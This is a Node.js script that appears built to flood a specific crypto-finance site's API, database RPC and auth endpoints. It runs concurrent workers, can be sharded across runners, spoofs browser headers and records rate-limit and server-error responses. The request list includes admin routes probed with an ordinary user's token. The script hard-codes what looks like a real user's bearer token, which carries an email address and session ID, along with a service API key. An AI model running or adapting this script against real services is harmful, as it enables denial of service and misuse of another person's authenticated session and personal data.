#!/usr/bin/env node
const API = 'https://api.bitfifinance.com';
const AUTH = 'https://auth.bitfifinance.com';
const TOKEN = 'eyJhbGciOiJFUzI1NiIsImtpZCI6IjIyODI0MTcxLTM3MGItNGJmZC1hYmJhLTdlMjhkOWI3NTQ5NCIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJodHRwczovL3V1bHRxZWZ3YWxoeHZtY3l6aWhsLnN1cGFiYXNlLmNvL2F1dGgvdjEiLCJzdWIiOiJjNmQ4YjFmYi03ZWYxLTQ4NGQtOTdlZS03N2Y0Y2Y5NzZiMjYiLCJhdWQiOiJhdXRoZW50aWNhdGVkIiwiZXhwIjoxNzk4NDc0NjIwLCJpYXQiOjE3OTg0NzEwMjAsImVtYWlsIjoia2FzZXkuc2VpZG9uQGZ1bGxjb250Lm9yZyIsInBob25lIjoiIiwiYXBwX21ldGFkYXRhIjp7InByb3ZpZGVyIjoiZW1haWwiLCJwcm92aWRlcnMiOlsiZW1haWwiXX0sInVzZXJfbWV0YWRhdGEiOnsiY291bnRyeSI6IlVTIiwiZW1haWwiOiJrYXNleS5zZWlkb25AZnVsbGNvbnQub3JnIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInBob25lX3ZlcmlmaWVkIjpmYWxzZSwic3BvbnNvcl91c2VybmFtZSI6IkJpdEZpIiwic3ViIjoiYzZkOGIxZmItN2VmMS00ODRkLTk3ZWUtNzdmNGNmOTc2YjI2IiwidGVybXNfdmVyc2lvbiI6IjIwMjYtMTIifSwicm9sZSI6ImF1dGhlbnRpY2F0ZWQiLCJhYWwiOiJhYWwyIiwiYW1yIjpbeyJtZXRob2QiOiJ0b3RwIiwidGltZXN0YW1wIjoxNzk4NDQwODk4fSx7Im1ldGhvZCI6Im90cCIsInRpbWVzdGFtcCI6MTc5ODQwNjkzMH1dLCJzZXNzaW9uX2lkIjoiNTM3MDRlMmUtYWViMy00OTQ2LWJlYjAtMjc4OWYxNGNkZTQyIiwiaXNfYW5vbnltb3VzIjpmYWxzZX0.wrgEv3g6okwY3SwwvgeBWH_GOX3qupB42aSJX56_tUVcth0p8jC1fmHxz683X3CeMUNpZnTCsJcJSUv2brIu3Q';
const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const USER_ID = 'c6d8b1fb-7ef1-484d-97ee-77f4cf976b26';

const argv = process.argv.slice(2);
function arg(name, def) {
  const i = argv.indexOf(name);
  return i >= 0 && argv[i + 1] !== undefined ? argv[i + 1] : def;
}
const SHARD = parseInt(arg('--shard', '0'), 10) || 0;
const DURATION = (parseInt(arg('--seconds', '720'), 10) || 720) * 1000;
const CONC = parseInt(arg('--concurrency', '50'), 10) || 50;
const TIMEOUT = 5000;
const START = Date.now();
const END = START + DURATION;

const BH = {
  'Accept': 'application/json, text/plain, */*',
  'Accept-Language': 'fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7',
  'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Origin': 'https://bitfifinance.com',
  'Referer': 'https://bitfifinance.com/',
};
const authHeaders = { ...BH, Authorization: 'Bearer ' + TOKEN };
const api = (path) => ({ name: path, url: API + path, method: 'GET', headers: authHeaders, interval: 250 });

const apiRoutes = [
  '/me/profile',
  '/me/balances',
  '/me/transactions?limit=50&offset=0',
  '/me/network?period=all',
  '/me/contracts',
  '/me/contracts/runtime',
  '/me/rewards?limit=50&offset=0',
  '/me/salaries',
  '/me/deposits?limit=50&offset=0',
  '/me/withdrawals?limit=50&offset=0',
  '/me/internal-transfers?limit=50&offset=0',
  '/me/commissions',
  '/public/landing-stats',
  '/admin/me',
  '/admin/internal-transfers',
  '/me/card-views',
  '/me/community',
  '/me/deposit-address',
  '/me/internal-transfers/contacts',
  '/me/internal-transfers/runtime',
  '/me/network/members?limit=20&offset=0',
  '/me/network/members/search?q=probe',
  '/me/payment-runtime',
  '/me/public-cards',
  '/me/push/config',
  '/me/scheduled-transfers',
  '/me/security/mfa',
  '/me/security/passkeys',
  '/me/sessions',
  '/me/support/tickets?limit=20&offset=0',
  '/me/telegram',
  '/me/wrapped/2026',
  '/me/withdrawal-options',
].map(api);

const pr = (name, path, init, interval) => ({
  name,
  url: AUTH + '/rest/v1/' + path,
  method: init.method || 'GET',
  headers: { ...BH, apikey: ANON, Authorization: 'Bearer ' + (init.anon ? ANON : TOKEN), 'Content-Type': 'application/json' },
  body: init.body ? JSON.stringify(init.body) : undefined,
  interval,
});

const postgrestRoutes = [
  pr('profiles.select', `profiles?select=id,email,role,username&id=eq.${USER_ID}`, {}, 300),
  pr('rpc.sponsor_lookup', 'rpc/sponsor_lookup', { anon: true, method: 'POST', body: { p_username: 'BitFi' } }, 250),
  pr('rpc.sponsor_card', 'rpc/sponsor_card', { anon: true, method: 'POST', body: { p_username: 'BitFi' } }, 250),
  pr('rpc.my_network_member_search', 'rpc/my_network_member_search', { method: 'POST', body: { p_query: 'probe', p_limit: 20 } }, 250),
  pr('rpc.my_rank', 'rpc/my_rank', { method: 'POST', body: {} }, 250),
  pr('rpc.my_network_member_summary', 'rpc/my_network_member_summary', { method: 'POST', body: {} }, 250),
  pr('rpc.my_commission_totals', 'rpc/my_commission_totals', { method: 'POST', body: {} }, 250),
];

const authRoutes = [
  { name: 'auth.settings', url: AUTH + '/auth/v1/settings', method: 'GET', headers: { ...BH, apikey: ANON }, interval: 250 },
];

const routes = [...apiRoutes, ...postgrestRoutes, ...authRoutes];
// shard offset: rotate the route order and stagger initial due times
for (let i = 0; i < routes.length; i++) {
  routes[i].due = START + ((i * 37 + SHARD * 251) % 1000);
  routes[i].ok = 0;
  routes[i].err = 0;
}

const stats = { sent: 0, ok: 0, r429: 0, r4xx: 0, r5xx: 0, r3xx: 0, err: 0, timeout: 0, bytes: 0, latSum: 0, latMax: 0, statuses: {}, routeStats: {}, errors: {} };
let stopped = false;

function routeStat(name) {
  if (!stats.routeStats[name]) stats.routeStats[name] = { sent: 0, statuses: {} };
  return stats.routeStats[name];
}

async function fire(r) {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), TIMEOUT);
  const t0 = Date.now();
  try {
    const res = await fetch(r.url, { method: r.method, headers: r.headers, body: r.body, signal: ctl.signal });
    const text = await res.text();
    const dt = Date.now() - t0;
    stats.sent++;
    stats.latSum += dt;
    if (dt > stats.latMax) stats.latMax = dt;
    stats.bytes += text.length;
    const st = String(res.status);
    stats.statuses[st] = (stats.statuses[st] || 0) + 1;
    const rs = routeStat(r.name);
    rs.sent++;
    rs.statuses[st] = (rs.statuses[st] || 0) + 1;
    if (res.status === 429) stats.r429++;
    else if (res.status >= 500) stats.r5xx++;
    else if (res.status >= 400) stats.r4xx++;
    else if (res.status >= 300) stats.r3xx++;
    else stats.ok++;
  } catch (e) {
    const dt = Date.now() - t0;
    stats.sent++;
    stats.latSum += dt;
    if (dt > stats.latMax) stats.latMax = dt;
    const msg = e && e.name === 'AbortError' ? 'timeout' : (e && (e.cause?.code || e.code || e.message)) || 'error';
    const key = String(msg).slice(0, 60);
    if (e && e.name === 'AbortError') stats.timeout++;
    stats.err++;
    stats.errors[key] = (stats.errors[key] || 0) + 1;
    const rs = routeStat(r.name);
    rs.sent++;
    rs.statuses[key] = (rs.statuses[key] || 0) + 1;
  } finally {
    clearTimeout(t);
  }
}

async function worker(id) {
  while (!stopped && Date.now() < END) {
    // pick the route with the earliest due time (offset per shard via index rotation)
    let best = null;
    let bestIdx = -1;
    for (let k = 0; k < routes.length; k++) {
      const idx = (k + SHARD * 7 + id) % routes.length;
      const r = routes[idx];
      if (r.due <= Date.now()) {
        best = r;
        bestIdx = idx;
        break;
      }
      if (!best || r.due < best.due) {
        best = r;
        bestIdx = idx;
      }
    }
    if (!best) break;
    const w = best.due - Date.now();
    if (w > 0) await sleep(Math.min(w, 1000));
    if (stopped || Date.now() >= END) break;
    best.due = Date.now() + best.interval + Math.floor(Math.random() * 50);
    await fire(best);
  }
}
const sleep = (ms) => new Promise((res) => setTimeout(res, ms));

function log(prefix) {
  const elapsed = (Date.now() - START) / 1000;
  const topStatuses = Object.entries(stats.statuses).sort((a, b) => b[1] - a[1]).slice(0, 8).map(([k, v]) => `${k}:${v}`).join(',');
  const topErrors = Object.entries(stats.errors).sort((a, b) => b[1] - a[1]).slice(0, 5).map(([k, v]) => `${k}:${v}`).join(',');
  const avg = stats.sent ? Math.round(stats.latSum / stats.sent) : 0;
  const inflight = stats.sent; // approximate
  console.log(
    `[shard ${SHARD}] ${prefix} t=${elapsed.toFixed(1)}s sent=${stats.sent} rps=${(stats.sent / Math.max(elapsed, 1)).toFixed(1)} ok=${stats.ok} 3xx=${stats.r3xx} 4xx=${stats.r4xx} 429=${stats.r429} 5xx=${stats.r5xx} err=${stats.err} (timeout=${stats.timeout}) avg_ms=${avg} max_ms=${stats.latMax} statuses={${topStatuses}} errors={${topErrors}} bytes=${stats.bytes}`
  );
  return inflight;
}

(async () => {
  console.log(`[shard ${SHARD}] start ${new Date().toISOString()} routes=${routes.length} api=${apiRoutes.length} postgrest=${postgrestRoutes.length} auth=${authRoutes.length} conc=${CONC} duration=${DURATION / 1000}s`);
  try { const ipr = await fetch('https://api.ipify.org?format=json', { signal: AbortSignal.timeout(5000) }); const ipj = await ipr.json(); console.log(`[shard ${SHARD}] runner_ip=${ipj.ip}`); } catch (e) { console.log(`[shard ${SHARD}] runner_ip=unknown ${e.message}`); }
  const workers = [];
  for (let i = 0; i < CONC; i++) workers.push(worker(i));
  const timer = setInterval(() => log('tick'), 15000);
  const stopTimer = setTimeout(() => { stopped = true; }, DURATION);
  await Promise.all(workers);
  clearInterval(timer);
  clearTimeout(stopTimer);
  stopped = true;
  await sleep(500);
  log('FINAL');
  console.log('ROUTE_DETAIL ' + JSON.stringify(stats.routeStats));
  process.exit(0);
})();
